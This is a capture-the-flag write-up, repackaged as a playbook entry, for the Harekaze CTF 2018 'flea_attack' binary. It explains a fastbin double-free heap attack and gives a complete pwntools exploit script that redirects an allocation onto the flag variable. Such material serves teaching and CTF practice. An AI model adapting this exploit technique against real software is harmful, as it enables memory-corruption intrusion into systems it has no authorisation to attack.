# Harekaze CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69BE4C45622FEBF2`
> Repository: VoidHack/write-ups
> Original path: Harekaze CTF 2018/pwn/flea_attack/README.md
> Source: https://github.com/VoidHack/write-ups/blob/d9f8d0114ebdbc43f7b8eb2a367d39aad396faba/Harekaze%20CTF%202018/pwn/flea_attack/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Harekaze CTF 2018
**Difficulty:** 

## Description

Category: | Points: | Writeup Author Exploitation | 200 | merrychap Description: nc problem.harekaze.com 20175

## Concept

Okay, we know that we can create chunks of any sizes. And also we're able to delete any chunk. Let's try to make a double free attack. You can read about it here. Double free attack gives us an opportunity to create two different pointers that point to the same chunk. We will be working with fastbin chunks. If we try to do the same operations in given binary, then we find out that it attack really works here.

## Objective

Reproduce the documented solution for Harekaze CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Gets comment function
- Find a vulnerability
- Exploit

## Tools

netcat, python, pwntools, file, ida

## Phases

### exploitation: Solution

Alright, we're given the flea_attack binary. Now we know that it's 64-bit ELF. First of all, we have to understand how this thing works.

```bash
file flea_attack.elf
    flea_attack.elf: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, not stripped
```

### analysis: Gets comment function

Also, it's important where comment and flag variables located. Using IDA Pro we can find out the next:

```asm
.bss:204000 comment         db    ? ;
.bss:204001                 db    ? ;
.bss:204002                 db    ? ;
.bss:204003                 db    ? ;

...........

.bss:204080                 public flag
.bss:204080 flag            db    ? ;
.bss:204081                 db    ? ;
.bss:204082                 db    ? ;
.bss:204083                 db    ? ;
.bss:204084                 db    ? ;
.bss:204085                 db    ? ;
.bss:204086                 db    ? ;

...........

.bss:2040AE                 db    ? ;
.bss:2040AF                 db    ? ;
```

### analysis: Find a vulnerability

Okay, we know that we can create chunks of any sizes. And also we're able to delete any chunk. Let's try to make a double free attack. You can read about it here. Double free attack gives us an opportunity to create two different pointers that point to the same chunk. We will be working with fastbin chunks. If we try to do the same operations in given binary, then we find out that it attack really works here.

```c
1   a = malloc(30);
2   b = malloc(30);
3   c = malloc(30);
4 
5   free(a);   //   head --> a --> tail
6   free(b);   //   head --> b --> a --> tail
7   free(a);   //   head --> a --> b --> a --> tail
8 
9   d = malloc(30)  //   head --> b --> a --> tail
10  e = malloc(30)  //   head --> a --> tail
11  f = malloc(30)  //   head --> tail

//   d and f point to the same chunk!
```

**Expected:** gives us an opportunity to create two different pointers that point to the same chunk.

### exploitation: Exploit

You can read exploit.py file or just read the code below:

```python
import struct

from pwn import *

def to_num(addr):
    return struct.unpack('Q', addr)[0]

def to_addr(num):
    return struct.pack('Q', num)

def comment(pc, com):
    pc.recvuntil('note:')
    pc.sendline(com)

def add(pc, size, name, fl=False, print_flag=False):
    pc.recvuntil('> ')
    pc.sendline('1')
    pc.recvuntil('Size: ')
    pc.sendline(size)
    pc.recvuntil('Name: ')
    pc.sendline(name)
    if not fl:
        pc.recvline()
    name = pc.recvline()[6:-1]
    resp = pc.recvline()
    if print_flag:
        print(resp)
    addr = pc.recvline()[6:-1]
    return name, addr

def delete(pc, addr):
    pc.recvuntil('> ')
    pc.sendline('2')
    pc.recvuntil('Addr: ')
    pc.sendline(addr)
    pc.recvuntil('3. Exit')
    pc.recvuntil('3. Exit')

def main():
    flag = '\x56\x40\x20\x00\x00\x00\x00\x00'

    pc = remote('problem.harekaze.com', 20175)
    
    comment(pc, 'A' * 94 + '\x41\x00')
    name1, addr1 = add(pc, '45', 'AAAA')
    name2, addr2 = add(pc, '45', 'BBBB')
    name3, addr3 = add(pc, '45', 'CCCC')

    delete(pc, addr1)
    delete(pc, addr2)
    delete(pc, addr1)

    name4, addr4 = add(pc, '45', flag, True)  # after allocating name6, fastbin's top chunk will be changed to desirable address (flag variable).
    name5, addr5 = add(pc, '45', '', True)
    name6, addr6 = add(pc, '45', flag, True)
    
    print(addr4)  # check if double free works
    print(addr6)

    delete(pc, addr4)

    name7, addr7 = add(pc, '45', '')
    name8, addr8 = add(pc, '45', 'AAAAAAAAAAAAAAAAAAAAAAAAA', print_flag=True)

    pc.interactive()

if __name__ == '__main__':
    main()
```

## Source

- Repository: `VoidHack/write-ups`
- Path: `Harekaze CTF 2018/pwn/flea_attack/README.md`
- Commit: `d9f8d0114ebdbc43f7b8eb2a367d39aad396faba`
- URL: https://github.com/VoidHack/write-ups/blob/d9f8d0114ebdbc43f7b8eb2a367d39aad396faba/Harekaze%20CTF%202018/pwn/flea_attack/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
